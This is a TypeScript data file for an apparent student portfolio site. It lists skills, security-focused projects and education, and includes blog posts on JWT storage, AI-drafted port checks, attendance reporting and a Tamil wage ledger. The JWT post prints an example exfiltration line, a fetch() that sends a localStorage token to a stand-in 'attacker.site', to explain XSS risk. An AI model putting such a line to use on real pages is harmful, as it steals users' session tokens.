import {milestones} from "./milestones";
export interface Skill {
  name: string;
  category: 'programming' | 'security' | 'web' | 'ai' | 'tools';
  level: number; // 0-100
  info: string;
}

export interface Project {
  slug: string;
  title: string;
  tagline: string;
  description: string;
  role: string;
  timeline: string;
  status: 'Completed' | 'In Progress' | 'Featured';
  techStack: string[];
  githubUrl: string;
  liveUrl?: string;
  features: string[];
  securityHighlights?: string[];
  architecture?: string[];
  gallery?: string[];
}

export interface Education {
  degree: string;
  institution: string;
  location: string;
  timeline: string;
  grade: string;
  coursework: string[];
  semesters: { sem: string; gpa: string }[];
}

export interface Certification {
  id: string;
  title: string;
  issuer: string;
  date: string;
  category: 'security' | 'cloud' | 'programming' | 'networking';
  credentialId?: string;
  verifyUrl?: string;
}

export interface Achievement {
  title: string;
  event: string;
  date: string;
  category: 'hackathon' | 'leadership' | 'academic' | 'workshop';
  description: string;
}

export interface BlogPost {
  slug: string;
  title: string;
  date: string;
  category: 'cybersecurity' | 'ai' | 'fullstack';
  summary: string;
  content: string; // Markdown formatted string
  tags: string[];
}

export const skillsData: Skill[] = [
  // Programming
  { name: 'Python', category: 'programming', level: 90, info: 'Scripting, AI modeling, packet processing with Scapy' },
  { name: 'Java', category: 'programming', level: 85, info: 'OOP architecture, design patterns, backend threads' },
  { name: 'C Language', category: 'programming', level: 80, info: 'System level commands, low level memory concepts' },
  { name: 'JavaScript', category: 'programming', level: 90, info: 'Modern ES6+, DOM interactions, event listeners' },
  { name: 'SQL', category: 'programming', level: 85, info: 'Relational queries, transaction isolations, indexing' },

  // Cyber Security
  { name: 'Linux / Kali Linux', category: 'security', level: 90, info: 'Terminal mastery, shell scripting, system admin' },
  { name: 'Nmap & Wireshark', category: 'security', level: 85, info: 'Port scanning, traffic inspection, packet decodes' },
  { name: 'Burp Suite & OWASP 10', category: 'security', level: 80, info: 'Web vuln assessments, XSS, CSRF, Injection analysis' },
  { name: 'Computer Networks', category: 'security', level: 88, info: 'TCP/IP model, routing protocols, subnetting, DNS' },
  { name: 'Cryptography', category: 'security', level: 75, info: 'Symmetric/Asymmetric encryption, hashing, RSA, AES-256' },

  // Web
  { name: 'React / Next.js', category: 'web', level: 92, info: 'App Router, SSG, SSR, hooks, state management' },
  { name: 'Tailwind CSS', category: 'web', level: 95, info: 'Responsive configurations, custom themes, utility classes' },
  { name: 'Node.js & Express', category: 'web', level: 88, info: 'REST API architecture, JWT authentication, middleware' },
  { name: 'MongoDB', category: 'web', level: 85, info: 'Aggregation frameworks, Mongoose modeling, indexing' },
  { name: 'HTML5 & CSS3', category: 'web', level: 95, info: 'Semantic structures, flexbox, grid, keyframe motion' },

  // AI
  { name: 'Prompt Engineering', category: 'ai', level: 92, info: 'Few-shot learning, system prompts, structure validation' },
  { name: 'Generative AI Tools', category: 'ai', level: 90, info: 'API bindings, LLM orchestration, retrieval architectures' },
  { name: 'ML Fundamentals', category: 'ai', level: 75, info: 'Regression models, Random Forests, Scikit-learn, PyTorch' },

  // Tools
  { name: 'Git & GitHub', category: 'tools', level: 90, info: 'Commit management, pull requests, action pipelines' },
  { name: 'VS Code', category: 'tools', level: 95, info: 'Extensions, configuration profiles, integrated CLI' },
  { name: 'Postman', category: 'tools', level: 88, info: 'API endpoint mocking, collection runner, header testing' },
  { name: 'Docker (Basics)', category: 'tools', level: 70, info: 'Containerized environments, image building, docker-compose' }
];

export const projectsData: Project[] = [
  {
    slug: 'career-advisory',
    title: 'AI-Based Career & Education Advisory System',
    tagline: 'An intelligent portal streamlining academic advisory, skill evaluation, and roadmap planning.',
    description: 'Developed an end-to-end web portal to guide students from career profiling up to resume enhancement. Leveraging AI engines to examine gaps and curate roadmaps, this system acts as a digital mentor conforming to rigorous cyber security protocols.',
    role: 'Full Stack & AI Architect (Lead)',
    timeline: 'Dec 2025 - Mar 2026',
    status: 'Featured',
    techStack: ['Next.js', 'React', 'Tailwind CSS', 'Node.js', 'Express', 'MongoDB', 'Google Gemini API', 'JWT Security'],
    githubUrl: 'https://github.com/nanthishvaran17/Career-Advisor',
    features: [
      'AI Career Recommendation: Assesses user interests, academic background, and strengths to suggest personalized careers.',
      'Scholarship Matching Engine: Correlates user demographics and grade matrices with dynamic scholarship databases.',
      'Skill Gap Analyzer: Parses user-uploaded resumes and contrasts them with current industry jobs, flagging missing technical skills.',
      'AI Roadmap Generator: Constructs week-by-week actionable study guides using generative intelligence models.',
      'Student Dashboard: Visualizes academic growth, roadmap completion rates, and application logs using analytical panels.',
      'Secure Authentication: Implements HTTP-Only JWT tokens, CSRF protection headers, and strict database query sanitization.'
    ],
    securityHighlights: [
      'XSS Prevention: Data input fields sanitizing HTML scripts using DOMPurify guidelines.',
      'JWT with HttpOnly Cookies: Defends authentication tokens against client-side script interception.',
      'Helmet Headers: Enforces Content Security Policies (CSP), frame guards, and strict transport security (HSTS).',
      'Rate Limiting Middleware: Mitigates automated script spamming on career analysis endpoints.'
    ],
    architecture: [
      'Client Interface: Responsive Next.js application managing states and rendering dashboards.',
      'Secure API Gateway: Express server processing validation tokens and rate limits.',
      'AI Inference Layer: Integration with Gemini API utilizing optimized contextual system instructions.',
      'Data Layer: MongoDB cluster housing profiles, roadmaps, and scholarship indexes with encryption-at-rest.'
    ]
  },
  {
    slug: 'cybershield-ids',
    title: 'CyberShield Intrusion Detection',
    tagline: 'An AI-powered packet inspector checking signatures for security compromises.',
    description: 'Built a lightweight Python engine mapping packet signals and running binary classifications to identify network scan sweeps and DDoS attempt waves, sending alerts to a React-based security operations center (SOC) dashboard.',
    role: 'Security Engineer',
    timeline: 'Aug 2025 - Oct 2025',
    status: 'Completed',
    techStack: ['Python', 'Scapy', 'Scikit-learn', 'React', 'Tailwind CSS', 'WebSocket'],
    githubUrl: 'https://github.com/nanthishvaran17/CyberShield-IDS',
    features: [
      'Packet Sniffing: Intercepting Layer 3-4 traffic on interface cards via custom Python Scapy scripts.',
      'Anomaly Detection: Runs packet metrics through a trained Random Forest model to distinguish scans from standard traffic.',
      'Live Threat Visualizer: Connects packet streams to web interfaces via WebSockets to show real-time graphs.',
      'Auto IP Ban Rule: Generates bash-level iptables rules blocking malicious source IPs instantly.'
    ]
  },
  {
    slug: 'securevault-pass',
    title: 'SecureVault Password Manager',
    tagline: 'A local-first, zero-knowledge credentials manager using secure cryptography.',
    description: 'Crafted an offline desktop app storing passwords in local encrypted JSON stores. Keys are derived strictly client-side, ensuring credentials never cross network networks in plaintext.',
    role: 'Lead Developer',
    timeline: 'May 2025 - Jul 2025',
    status: 'Completed',
    techStack: ['Electron.js', 'React', 'Tailwind CSS', 'Node.js Crypto API'],
    githubUrl: 'https://github.com/nanthishvaran17/SecureVault',
    features: [
      'AES-256-GCM Encryption: Secures raw credentials with random IV generation for every item.',
      'PBKDF2 Key Derivation: Derives master hashes with 100,000 iterations to protect against brute-force attacks.',
      'Strength Gauge: Displays entropy analyses on passwords being created.',
      'Auto-wipe Clipboard: Automatically purges copied passwords from memory buffers after 25 seconds.'
    ]
  }
];

export const educationData: Education[] = [
  {
    degree: 'B.E. Computer Science and Engineering (Cyber Security)',
    institution: 'Nandha Engineering College',
    location: 'Erode, Tamil Nadu, India',
    timeline: '2023 - Present',
    grade: 'CGPA: 8.90 / 10.00 (Current)',
    coursework: [
      'Cryptography & Network Security',
      'Operating Systems (Linux Administration)',
      'Design & Analysis of Algorithms',
      'Database Management Systems',
      'Object Oriented Programming',
      'Computer Networks & Protocols'
    ],
    semesters: [
      { sem: 'Semester I', gpa: '8.30' },
      { sem: 'Semester II', gpa: '8.45' },
      { sem: 'Semester III', gpa: '8.50' },
      { sem: 'Semester IV', gpa: 'Coming Soon' }
    ]
  }
];

export const certsData: Certification[] = milestones.filter(m=>m.group==="Learning").map(m=>({
  id:m.id,title:m.title,issuer:m.issuer,date:m.date,credentialId:m.code,
  category:["cisco","cisco-intro","hp-security","cs50","forage","microsoft","network"].includes(m.id)?"security":"programming"
}));
export const achievementsData: Achievement[] = milestones.filter(m=>m.group!=="Learning").map(m=>({
  title:m.title,event:m.issuer,date:m.date,description:m.note,
  category:m.group==="Leadership"?"leadership":m.group==="Events"?"workshop":"academic"
}));

export const readingTime=(text:string)=>Math.max(1,Math.ceil(text.trim().split(/\s+/).length/210));
export const blogsData: BlogPost[] = [
  {
    slug: 'demystifying-jwt-security',
    title: 'Demystifying JWT: How to Secure Web API Tokens',
    date: 'June 18, 2026',
    category: 'cybersecurity',
    summary: 'A deep-dive look at securing JSON Web Tokens against local storage inspection and Cross-Site Scripting (XSS) traps.',
    tags: ['JWT', 'Web Security', 'NodeJS', 'OWASP'],
    content: `
# Demystifying JWT: How to Secure Web API Tokens

JSON Web Tokens (JWT) are the standard for managing user authorizations in modern applications. However, standard implementations often leave security vulnerabilities. Let's look at how to protect these tokens.

## The Threat: Storing Tokens in LocalStorage
Many tutorials tell you to store JWTs in local storage:
\`\`\`javascript
localStorage.setItem('token', response.token);
\`\`\`
**Why this is dangerous:** Local storage can be read by any JavaScript running on your page. If your site has a Cross-Site Scripting (XSS) bug (e.g. from an unescaped comment box), an attacker can easily grab this token:
\`\`\`javascript
fetch('https://attacker.site/steal?token=' + localStorage.getItem('token'));
\`\`\`

## The Cure: HttpOnly Cookies
By transferring tokens through **HttpOnly Cookies**, we deny browser scripts direct access to our authentication states.

### Setting the Cookie in Express
\`\`\`javascript
res.cookie('token', token, {
  httpOnly: true,
  secure: true, // Requires HTTPS
  sameSite: 'strict', // Blocks CSRF attempts
  maxAge: 3600000 // 1 hour
});
\`\`\`

## Conclusion
Always protect authentication channels by moving credentials out of local-storage vectors.
    `
  },
  {
    slug: 'ai-in-penetration-testing',
    title: 'Leveraging Generative AI for Penetration Testing Scripts',
    date: 'May 02, 2026',
    category: 'ai',
    summary: 'Using LLMs responsibly to draft automation scripts for vulnerability scanning, port checks, and reporting.',
    tags: ['Generative AI', 'Python', 'Nmap', 'Red Teaming'],
    content: `
# Leveraging Generative AI for Penetration Testing Scripts

Using artificial intelligence in cyber security isn't just a future concept — it's here now. AI models can help developers draft network scripts quickly, but it requires precise prompt structures.

## Designing Secure System Prompts
To get secure and useful scripts, we structure our prompts carefully:
> "System: You are an ethical security audit engine. Generate a Python socket script testing if port 443 is accepting requests, including clean error handlers."

## The Python Script
Here is a script generated to test ports:
\`\`\`python
import socket

def test_connection(host, port):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2.0)
        s.connect((host, port))
        print(f"[+] Connection success on {host}:{port}")
        s.close()
    except Exception as e:
        print(f"[-] Connection failed: {e}")

test_connection("localhost", 443)
\`\`\`

## Safety Notice
Only run test scripts against servers you own or have explicit, signed permission to test.
    `
  },
{slug:"contest-attendance",title:"Why a timeout never counts as an absence",date:"January 1, 2027",category:"fullstack",tags:["FastAPI","Attendance","Data quality"],summary:"A decision I made while leading the Nandha LeetCode Tracker team.",content:`
## A row with no result
Imagine a Sunday contest ends and a faculty member opens the report. One student has an empty result. Did they stay home, enter and solve nothing, or did our request time out?
## Three different answers
I kept the attendance decision separate from the problem count. A verified entry with zero solves still counts as attendance. A failed lookup stays pending. An absence needs a completed check that supports that conclusion.
## The test I care about
Start with a timeout. Retry with a verified entry and zero solves. The report should move one student from pending to attended. The solved count should stay exactly where it was. That small example tells me more about the report than a screen full of green ticks.`},
{slug:"tamil-ledger",title:"What a weekly wage sounds like in Tamil",date:"January 1, 2027",category:"fullstack",tags:["Flutter","Tamil","Accessibility"],summary:"How I explain a balance in Mestri Ledger, one deduction at a time.",content:`
## The question at payday
A balance of ₹2,500 is easy to put on a screen. The harder question is how someone on a construction site can check that number without asking the person holding the phone to explain every field.
## Read the calculation aloud
Take a sample week. Earnings are ₹6,600. Subtract a ₹1,000 advance, ₹100 for tea and ₹3,000 already paid. That leaves ₹2,500. In Tamil the last line can be as simple as “இன்னும் தர வேண்டியது இரண்டாயிரத்து ஐநூறு ரூபாய்.”
## Keep the details close
I want someone who hears the total to be able to check the advance too. That is why the ledger keeps the entries behind the balance. If a payment changes, both the spoken amount and the screen need to use the same calculation.`}
];
